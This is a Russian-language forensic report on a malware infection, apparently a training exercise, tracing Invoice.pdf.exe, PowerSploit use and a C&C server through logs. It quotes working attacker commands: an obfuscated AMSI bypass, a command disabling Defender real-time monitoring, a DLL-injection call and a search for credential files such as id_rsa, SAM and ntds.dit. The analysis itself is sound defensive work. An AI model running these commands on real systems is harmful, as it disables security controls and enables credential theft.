2024-02-02T18:06:04.000+0300,johndoe,,,,PowerSploit.psd1,C:\Users\johndoe\PowerSploit.psd1,"@{\x0A# Script module or binary module file associated with this manifest.\x0AModuleToProcess = 'PowerSploit.psm1'\x0A\x0A# Version number of this module.\x0AModuleVersion = '3.0.0.0'\x0A\x0A# ID used to uniquely identify this module\x0AGUID = '6753b496-d842-40a3-924a-0f09e248640c'\x0A\x0A# Author of this module\x0AAuthor = 'Matthew Graeber'\x0A\x0A# Copyright statement for this module\x0ACopyright = 'BSD 3-Clause'\x0A\x0A# Description of the functionality provided by this module\x0ADescription = 'PowerSploit is a collection of Microsoft PowerShell modules that can be used to aid penetration testers and red team operator during all phases of an engagement.'\x0A\x0A# Minimum version of the Windows PowerShell engine required by this module\x0APowerShellVersion = '2.0'\x0A\x0A# Functions to export from this module\x0AFunctionsToExport = @(\x0A    'Add-NetUser',\x0A    'Add-ObjectAcl',\x0A    'Add-Persistence',\x0A    'Add-ServiceDacl',\x0A    'Convert-NameToSid',\x0A    'Convert-NT4toCanonical',\x0A    'Convert-SidToName',\x0A    'Copy-ClonedFile',\x0A    'Find-AVSignature',\x0A    'Find-ComputerField',\x0A    'Find-ForeignGroup',\x0A    'Find-ForeignUser',\x0A    'Find-GPOComputerAdmin',\x0A    'Find-GPOLocation',\x0A    'Find-InterestingFile',\x0A    'Find-LocalAdminAccess',\x0A    'Find-PathDLLHijack',\x0A    'Find-ProcessDLLHijack',\x0A    'Find-ManagedSecurityGroups',\x0A    'Find-UserField',\x0A    'Get-ADObject',\x0A    'Get-ApplicationHost',\x0A    'Get-CachedRDPConnection',\x0A    'Get-ComputerDetails',\x0A    'Get-ComputerProperty',\x0A    'Get-CurrentUserTokenGroupSid',\x0A    'Get-DFSshare',\x0A    'Get-DomainPolicy',\x0A    'Get-ExploitableSystem',\x0A    'Get-GPPPassword',\x0A    'Get-HttpStatus',\x0A    'Get-Keystrokes',\x0A    'Get-LastLoggedOn',\x0A    'Get-ModifiablePath',\x0A    'Get-ModifiableRegistryAutoRun',\x0A    'Get-ModifiableScheduledTaskFile',\x0A    'Get-ModifiableService',\x0A    'Get-ModifiableServiceFile',\x0A    'Get-NetComputer',\x0A    'Get-NetDomain',\x0A    'Get-NetDomainController',\x0A    'Get-NetDomainTrust',\x0A    'Get-NetFileServer',\x0A    'Get-NetForest',\x0A    'Get-NetForestCatalog',\x0A    'Get-NetForestDomain',\x0A    'Get-NetForestTrust',\x0A    'Get-NetGPO',\x0A    'Get-NetGPOGroup',\x0A    'Get-NetGroup',\x0A    'Get-NetGroupMember',\x0A    'Get-NetLocalGroup',\x0A    'Get-NetLoggedon',\x0A    'Get-NetOU',\x0A    'Get-NetProcess',\x0A    'Get-NetRDPSession',\x0A    'Get-NetSession',\x0A    'Get-NetShare',\x0A    'Get-NetSite',\x0A    'Get-NetSubnet',\x0A    'Get-NetUser',\x0A    'Get-ObjectAcl',\x0A    'Get-PathAcl',\x0A    'Get-Proxy',\x0A    'Get-RegistryAlwaysInstallElevated',\x0A    'Get-RegistryAutoLogon',\x0A    'Get-SecurityPackages',\x0A    'Get-ServiceDetail',\x0A    'Get-SiteListPassword',\x0A    'Get-System',\x0A    'Get-TimedScreenshot',\x0A    'Get-UnattendedInstallFile',\x0A    'Get-UnquotedService',\x0A    'Get-UserEvent',\x0A    'Get-UserProperty',\x0A    'Get-VaultCredential',\x0A    'Get-VolumeShadowCopy',\x0A    'Get-Webconfig',\x0A    'Install-ServiceBinary',\x0A    'Install-SSP',\x0A    'Invoke-ACLScanner',\x0A    'Invoke-CheckLocalAdminAccess',\x0A    'Invoke-CredentialInjection',\x0A    'Invoke-DllInjection',\x0A    'Invoke-EnumerateLocalAdmin',\x0A    'Invoke-EventHunter',\x0A    'Invoke-FileFinder',\x0A    'Invoke-MapDomainTrust',\x0A    'Invoke-Mimikatz',\x0A    'Invoke-NinjaCopy',\x0A    'Invoke-Portscan',\x0A    'Invoke-PrivescAudit',\x0A    'Invoke-ProcessHunter',\x0A    'Invoke-ReflectivePEInjection',\x0A    'Invoke-ReverseDnsLookup',\x0A    'Invoke-ServiceAbuse',\x0A    'Invoke-ShareFinder',\x0A    'Invoke-Shellcode',\x0A    'Invoke-TokenManipulation',\x0A    'Invoke-UserHunter',\x0A    'Invoke-WmiCommand',\x0A    'Mount-VolumeShadowCopy',\x0A    'New-ElevatedPersistenceOption',\x0A    'New-UserPersistenceOption',\x0A    'New-VolumeShadowCopy',\x0A    'Out-CompressedDll',\x0A    'Out-EncodedCommand',\x0A    'Out-EncryptedScript',\x0A    'Out-Minidump',\x0A    'Remove-Comments',\x0A    'Remove-VolumeShadowCopy',\x0A    'Restore-ServiceBinary',\x0A    'Set-ADObject',\x0A    'Set-CriticalProcess',\x0A    'Set-MacAttribute',\x0A    'Set-MasterBootRecord',\x0A    'Set-ServiceBinPath',\x0A    'Test-ServiceDaclPermission',\x0A    'Write-HijackDll',\x0A    'Write-ServiceBinary',\x0A    'Write-UserAddMSI'\x0A)\x0A\x0A# List of all modules packaged with this module.\x0AModuleList = @( @{ModuleName = 'AntivirusBypass'; ModuleVersion = '3.0.0.0'; GUID = '7cf9de61-2bfc-41b4-a397-9d7cf3a8e66b'},\x0A                @{ModuleName = 'CodeExecution'; ModuleVersion = '3.0.0.0'; GUID = 'a8a6780b-e694-4aa4-b28d-646afa66733c'},\x0A                @{ModuleName = 'Exfiltration'; ModuleVersion = '3.0.0.0'; GUID = '75dafa99-1402-4e29-b5d4-6c87da2b323a'},\x0A                @{ModuleName = 'Recon'; ModuleVersion = '3.0.0.0'; GUID = '7e775ad6-cd3d-4a93-b788-da067274c877'},\x0A                @{ModuleName = 'ScriptModification'; ModuleVersion = '3.0.0.0'; GUID = 'a4d86266-b39b-437a-b5bb-d6f99aa6e610'},\x0A                @{ModuleName = 'Persistence'; ModuleVersion = '3.0.0.0'; GUID = '633d0f10-a056-41da-869d-6d2f75430195'},\x0A                @{ModuleName = 'PrivEsc'; ModuleVersion = '3.0.0.0'; GUID = 'efb2a78f-a069-4bfd-91c2-7c7c0c225f56'} )\x0A\x0APrivateData = @{\x0A\x0A    PSData = @{\x0A\x0A        # Tags applied to this module. These help with module discovery in online galleries.\x0A        Tags = @('security','pentesting','red team','offense')\x0A\x0A        # A URL to the license for this module.\x0A        LicenseUri = 'http://www.apache.org/licenses/LICENSE-2.0.html'\x0A\x0A        # A URL to the main website for this project.\x0A        ProjectUri = 'https://github.com/PowerShellMafia/PowerSploit'\x0A\x0A    }\x0A\x0A}\x0A\x0A}\x0A"
2024-02-02T18:06:04.000+0300,johndoe,,,,,,Import-Module .\PowerSploit.psd1
Попытки обхода защиты AMSI Это обфусцированный код для отключения AMSI механизма защиты PowerShell.

2024-02-02T18:26:38.000+0300,johndoe,,,,,,"S`eT-It`em ( 'V'+'aR' +'IA' + ('blE:1'+'q2') + ('uZ'+'x') ) ( [TYpE]( ""{1}{0}""-F'F','rE' ) ) ;( Get-varI`A`BLE ( ('1Q'+'2U') +'zX' ) -VaL).""A`ss`Embly"".""GET`TY`Pe""(( ""{6}{3}{1}{4}{2}{0}{5}"" -f('Uti'+'l'),'A',('Am'+'si'),('.Man'+'age'+'men'+'t.'),('u'+'to'+'mation.'),'s',('Syst'+'em') ) ).""g`etf`iElD""( ( ""{0}{2}{1}"" -f('a'+'msi'),'d',('I'+'nitF'+'aile') ),( ""{2}{4}{0}{1}{3}"" -f('S'+'tat'),'i',('Non'+'Publ'+'i'),'c','c,' )).""sE`T`VaLUE""(${n`ULl},${t`RuE} )"
2024-02-02T18:26:38.000+0300,johndoe,,,,,,"S`eT-It`em ( 'V'+'aR' +'IA' + ('blE:1'+'q2') + ('uZ'+'x') ) ( [TYpE]( ""{1}{0}""-F'F','rE' ) ) ;( Get-varI`A`BLE ( ('1Q'+'2U') +'zX' ) -VaL).""A`ss`Embly"".""GET`TY`Pe""(( ""{6}{3}{1}{4}{2}{0}{5}"" -f('Uti'+'l'),'A',('Am'+'si'),('.Man'+'age'+'men'+'t.'),('u'+'to'+'mation.'),'s',('Syst'+'em') ) ).""g`etf`iElD""( ( ""{0}{2}{1}"" -f('a'+'msi'),'d',('I'+'nitF'+'aile') ),( ""{2}{4}{0}{1}{3}"" -f('S'+'tat'),'i',('Non'+'Publ'+'i'),'c','c,' )).""sE`T`VaLUE""(${n`ULl},${t`RuE} )"
Отключение Windows Defender

2024-02-02T18:06:04.000+0300,johndoe,,,,,,Set-MpPreference -DisableRealtimeMonitoring $true
2024-02-02T18:26:38.000+0300,johndoe,,,,,,Set-MpPreference -DisableRealtimeMonitoring $true
Попытка DLL-инъекции

2024-02-02T18:26:38.000+0300,johndoe,,,,,,Invoke-DllInjection -ProcessID 4274 -Dll evil.dll
2024-02-02T18:26:38.000+0300,johndoe,,,,,,Invoke-DllInjection -ProcessID 4274 -Dll evil.dll
Исследование системных защитных механизмов

2024-02-02T18:26:38.000+0300,johndoe,,,,,,Get-ChildItem C:\Users\johndoe\AppData\Local\Microsoft\Protect
2024-02-02T18:26:38.000+0300,johndoe,,,,,,Get-ChildItem C:\Users\johndoe\AppData\Roaming\Microsoft\Protect
Что я еще увидел? Многие скрипты выполняются из временных папок ( SystemTemp ), сигнальчик подозрительной ативности

Таймлайн:

18:06:04 - Импорт PowerSploit и попытка откючения Defender

18:11:13 - Исследование системных папок и попытка использования Service Abuse ( Invoke-ServiceAbuse )

Далее идет выполнение различных системных скриптов.

18:26:38 - Повторная инициализация атаки с обфускацией AMSI и открытой попыткой DLL-инъекции

Детальная хронология кибератаки ( без уч. файла логов сетевых взаимодействий )
Фаза 1: Подготовка системы (18:00:05)
18:00:05.000 - Запуск стандартных процессов:

Telegram.exe (PID 8112, 11548) из C:\Users\johndoe\AppData\Roaming\Telegram Desktop\

OneDrive.exe (PID 8940) из C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\

firefox.exe (множество экземпляров) Новый раздел Системные процессы Windows Defender

Фаза 2: Начало компрометации (18:05:04-18:05:28)
18:05:04.000 - ПЕРВЫЙ ЗАПУСК ВРЕДОНОСА

Процесс: Invoice.pdf.exe (PID 10796)

Путь: C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe

Родитель: explorer.exe (PID 5380)

MD5: 34fe8093bc4ddceadb639d5edf28651f

18:05:28.000 - Вредонос запускает дочерние процессы:

cmd.exe (PID 920) → немедленно выполняет команды разведки

conhost.exe (PID 10956) - консоль для cmd

Фаза 3: Активная разведка (18:05:28-18:06:04)
18:05:28.000 - СИСТЕМНАЯ РАЗВЕДКА:

whoami.exe (PID 11444) - определение текущего пользователя

net.exe (PID 5140) → net1.exe (PID 640) с командой: net localgroup administrators - проверка привилегий

tasklist.exe (PID 10964) с параметром /SVC - анализ запущенных служб

Фаза 4: Отключение защиты и загрузка инструментов (18:06:04)
18:06:04.000 - POWERSHELL АКТИВАЦИЯ:

Импорт PowerSploit: Import-Module C:\Users\johndoe\PowerSploit.psd1

ОТКЛЮЧЕНИЕ DEFENDER: Set-MpPreference -DisableRealtimeMonitoring $true

Загрузка полного фреймворка PowerSploit с функциями:

Invoke-Mimikatz - кража учетных данных

Invoke-DllInjection - инъекция кода

Get-System - эскалация привилегий

67+ других эксплойтов

Фаза 5: Массовый поиск данных (18:10:07-18:20:11)
18:10:07.000 - ЗАПУСК МАССОВОГО ПОИСКА:

cmd.exe (PID 4280) запускает сложную команду поиска:

cmd dir /s/b *.kdbx *.key id_rsa *.ppk *.p12 *.pfx *.pem *.p7b *.config *.conf SAM SYSTEM ntds.dit *.vmdk *.vhd *.vhdx *.bak *.tmp %appdata%*.dat %appdata%*.log 2>nul | findstr /i /v "\Windows" 18:10:07.000 - ОТКРЫТИЕ POWERSPLOIT:

Notepad.exe (PID 1864) открывает C:\Users\johndoe\PowerSploit.psd1

Родитель: powershell.exe (PID 10500)

18:11:13.000 - SERVICE ABUSE:

Выполнение Invoke-ServiceAbuse через PowerSploit

18:15:09.000 - ПРОДОЛЖЕНИЕ ПОИСКА:

Новые экземпляры cmd.exe (PID 8492, 8496)

findstr.exe (PID 1440) для фильтрации результатов

18:16:05.000 - АНАЛИЗ СЛУЖБ ЗАЩИТЫ:

Команда: sc qc "XtaCache" | findstr BINARY_PATH_NAME | findstr /i /v /l /c:"c:\windows\system32"

Цель: поиск нестандартных путей служб для потенциальной замены

18:20:11.000 - ПРОВЕРКА ПРАВ ДОСТУПА:

icacls.exe - анализ разрешений файловой системы

Продолжение поиска через findstr.exe (PID 4896)

Фаза 6: Повторная активация и эскалация (18:25:14-18:26:42)
18:25:14.000 - ПОВТОРНЫЙ ЗАПУСК ВРЕДОНОСА:

Invoice.pdf.exe (PID 11500, 5420) - новые экземпляры

powershell.exe (PID 10500, 6212, 1888) - дополнительные сессии PowerShell

18:25:14.000 - ПОВТОРНОЕ ОТКРЫТИЕ POWERSPLOIT:

Notepad.exe (PID 11716) снова открывает PowerSploit.psd1

18:26:38.000 - ОБХОД AMSI И DLL-ИНЪЕКЦИЯ:

Выполнение обфусцированного кода для отключения AMSI

Попытка DLL-инъекции: Invoke-DllInjection -ProcessID 4274 -Dll evil.dll

Исследование защитных папок:

Get-ChildItem C:\Users\johndoe\AppData\Local\Microsoft\Protect

Get-ChildItem C:\Users\johndoe\AppData\Roaming\Microsoft\Protect

18:26:42.000 - ФИНАЛЬНЫЕ ДЕЙСТВИЯ:

Invoice.pdf.exe (PID 5420) запускает дополнительные cmd.exe (PID 5012)

conhost.exe (PID 4600, 3324) для новых консолей

Идем дальше. Переходим к network_extra_process_connections.csv. Опять пишем скрипт, чтобы оценить уровень "подозрительности" логов, далее мне будетудобнее делать анализ, т.к. данных много. Так, прогнал файл через скрипт, получил network_suspicion_scoring.csv . Отсортировал по сткпени подозрительности.

Проанализируем логи:

2024-02-02 18:22:57+03:00,johndoe,Invoice.pdf.exe,212.118.39.217,9090,300,КРИТИЧЕСКИЙ,ВРЕДОНОСНЫЙ ФАЙЛ; ИЗВЕСТНЫЙ C&C СЕРВЕР; ПОРТ БЭКДОРА (9090); НЕСТАНДАРТНЫЙ ПОРТ 9090; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация,,34fe8093bc4ddceadb639d5edf28651f,11500,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" "
2024-02-02 18:22:20+03:00,johndoe,Invoice.pdf.exe,212.118.39.217,9090,300,КРИТИЧЕСКИЙ,ВРЕДОНОСНЫЙ ФАЙЛ; ИЗВЕСТНЫЙ C&C СЕРВЕР; ПОРТ БЭКДОРА (9090); НЕСТАНДАРТНЫЙ ПОРТ 9090; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация,,34fe8093bc4ddceadb639d5edf28651f,5420,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" "
2024-02-02 18:01:54+03:00,johndoe,Invoice.pdf.exe,212.118.39.217,9090,280,КРИТИЧЕСКИЙ,ВРЕДОНОСНЫЙ ФАЙЛ; ИЗВЕСТНЫЙ C&C СЕРВЕР; ПОРТ БЭКДОРА (9090); НЕСТАНДАРТНЫЙ ПОРТ 9090; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Другое,,34fe8093bc4ddceadb639d5edf28651f,10796,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" "
Так, один и тот же адрес: 212.118.39.217. Порт: 9090 ( порт нестандартный для такого подключения, уже вызывает подозрения )

Если говорить в контексте общего времени атаки:

18:01:54 - Первое соединение 18:22:20 - Повторное соединение (эскалация) 18:22:57 - Активное соединение (эскалация)

Так, вот у нас системные процессы:

2024-02-02 18:08:22+03:00,,[System Process],212.73.87.13,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ АКТИВАЦИИ ВРЕДОНОСА; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Активация
2024-02-02 18:08:22+03:00,,[System Process],212.73.87.13,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ АКТИВАЦИИ ВРЕДОНОСА; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Активация
2024-02-02 18:25:01+03:00,,[System Process],103.224.182.207,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация
2024-02-02 18:25:01+03:00,,[System Process],103.224.182.207,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация
2024-02-02 18:25:01+03:00,,[System Process],103.224.182.207,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация
2024-02-02 18:25:01+03:00,,[System Process],103.224.182.207,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация
2024-02-02 18:09:26+03:00,,[System Process],68.219.88.225,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ АКТИВАЦИИ ВРЕДОНОСА; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Активация
2024-02-02 18:07:49+03:00,,[System Process],4.154.131.236,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ АКТИВАЦИИ ВРЕДОНОСА; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Активация
2024-02-02 18:24:29+03:00,,[System Process],103.224.182.207,443,75,ВЫСОКИЙ,СИСТЕМНЫЙ ПРОЦЕСС С СЕТЕВОЙ АКТИВНОСТЬЮ; ВРЕМЯ ЭСКАЛАЦИИ АТАКИ; НЕИЗВЕСТНЫЙ ВНЕШНИЙ IP,Эскалация
Т.е., что мы видим: cоединения от [System Process] в ключевые моменты атаки

Что у нас по времени логов Firefox

18:08:22 - 88.221.132.66:80 (Время активации) 18:09:26 - 146.75.1.140:443 (Время активации)
18:24:29 - 64.233.161.154:443 (Эскалация)

Системные службы с внешними IP.

CcmExec.exe с 103.224.182.207:443 и svchost.exe ( у него разные внегшние йпишники были на 443 ).

Итак, попробуем сделать хронологию:

18:01:54 - Первое соединение Invoice.pdf.exe с 212.118.39.217:9090

18:05:08 - Активация Firefox с подозрительными айпишником

18:07:49 - Системные процессы подключаются к внешним айпишником

18:08:22 - Массовая сетевая активность системных процессов

18:09:26 - Telegram и Firefox с внешними соединениями

18:22:20 - Повторное соединение с сервером управления атакой

18:22:57 - Активное соединение с сервером управления атакой + системные процессы

18:24:29 - Пик сетевой активности системных процессов

18:25:01 - Множественные HTTPS соединения

18:26:38 - Финальные соединения

Итак, после анализа всех данных можно переходить к ответу на вопросы:

1. Как скомпрометировали устройство сотрудника? (название вредоносного файла; как сотрудник мог его получить?);
Вредоносный файл: Invoice.pdf.exe

Расположение: C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe

Сотрудник мог получить файл через фишинговое письмо, поддельное уведомление о счете или скомпрометированный веб-сайт. Возможно, письмо в сервисе электронной почты, открытом в браузере. Файл использовал двойное расширение (.pdf.exe) для маскировки под документ. Перевод названия файла с английского - накладная ( счет ).

Т.е. ситуация вполне стандартная, возможно, человеку прислали файл во вложении к электронному письму ( злоумышленник мог либо подменить свой почтовый адрес, либо сделать похожий на чей-то ), сотрудник увидел файл с надписью "накладная", скачал его себе в загрузки. Алгоритмы защиты ( браузерные, например ), обманулись двойным расширением, человек увидел расширение pdf, для него этой информации хватило.

2. Какие инструменты использовал злоумышленник? Что пытался сделать?
PowerSploit (фреймворк для пост-эксплуатации)

Системные утилиты: whoami, net, tasklist, sc, icacls, findstr и др.

Обфусцированные PowerShell-скрипты

Цели:

Разведка системы (учетные записи, группы, службы)

Поиск и кража чувствительных данных (SSH-ключи, дампы SAM/SYSTEM)

Анализ защиты системы и прав доступа, соотв., обход защиты

Настроить скрытый способ возвращаться в систему в любой момент ( получение полного и постоянного доступа к системе )

3. IP-адрес C&C-сервера злоумышленника;
C&C-сервер: 212.118.39.217:9090

*4. Как злоумышленник обошел Windows Defender?
Выполнена команда PowerShell:

Set-MpPreference -DisableRealtimeMonitoring $true

Что банально понятно из самого названия команды, отключается мониторинг в реальном времени, позволяя беспрепятственно выполнять вредоносные скрипты и операции.

*5. Как злоумышленник обошел AMSI?
Использован обфусцированный скрипт, который изменяет AMSI

SeT-Item ( 'V'+'aR' +'IA' + ('blE:1'+'q2') + ('uZ'+'x') ) ( TYpE ) ; ( Get-varIABLE ( ('1Q'+'2U') +'zX' ) -VaL)."AssEmbly"."GETTYPe"(( "{6}{3}{1}{4}{2}{0}{5}" -f('Uti'+'l'),'A',('Am'+'si'),('.Man'+'age'+'men'+'t.'),('u'+'to'+'mation.'),'s',('Syst'+'em') ) )."getfiElD"( ( "{0}{2}{1}" -f('a'+'msi'),'d',('I'+'nitF'+'aile') ),( "{2}{4}{0}{1}{3}" -f('S'+'tat'),'i',('Non'+'Publ'+'i'),'c','c,' ))."sETVaLUE"(${nULl},${tRuE} )

Данный код принудительно помечает инициализацию AMSI как неудачную, что отключает сканирование скриптов.

P.S., не стал прикреплять скрипты на Python, с помощью которых производил обработку данных, так как посчитал, что отчет и так перегружен информацией. Тем не менее, все файлы скриптов у меня есть, готов их выслать по первому требованию.


